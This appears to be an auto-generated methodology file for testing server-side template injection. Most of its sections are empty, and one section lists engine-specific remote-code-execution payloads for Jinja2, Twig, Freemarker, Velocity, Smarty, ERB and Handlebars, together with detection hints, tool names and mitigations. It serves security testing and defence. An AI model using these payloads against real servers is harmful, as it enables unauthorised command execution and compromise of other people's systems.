# Methodology — Server-Side Template Injection

> Derived from 1 verified items. Regenerate with `python -m wks.methodgen --class ssti --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** Untrusted input is compiled by the template engine rather than treated as data, so the engine's expression language executes.

**References.** CWE-1336 · A03:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**Server-Side Template Injection (SSTI): user input in template rendering leads to RCE (Jinja2, Twig, Freemarker, Velocity, Smarty, ERB)**

SSTI occurs when user input is directly embedded in server-side templates. Engine-specific payloads: (1) Jinja2 (Python): {{config.__class__.__init__.__globals__['os'].popen('id').read()}}, {{''.__class__.__mro__[1].__subclasses__()}}; (2) Twig (PHP): {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}; (3) Freemarker (Java): <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}; (4) Velocity (Java): #set($str=$class.inspect('java.lang.String'.getClass().forName('java.lang.Runtime').getRuntime().exec('id'))); (5) Smarty (PHP): {php}system('id');{/php} or {system('id')}; (6) ERB (Ruby): <%= `id` %>; (7) Handlebars: {{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.push "return require('child_process').execSync('id');"}}{{/with}}{{/with}}{{/with}}. Detection: test template syntax injection, math operations ({{7*7}}), config/object access. Tools: tplmap, SSTI nuclei templates, custom payloads. Mitigation: Sandbox template engines, no user input in templates, use logic-less templates (Mustache), disable dangerous functions.

- *Disproof:* Sandbox template engines, no user input in templates, use logic-less templates, disable dangerous functions
- *Evidence:* high_confidence — [jinja2-ssti](local://jinja2-ssti); [owasp-ssti](local://owasp-ssti); [portswigger-ssti](local://portswigger-ssti)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
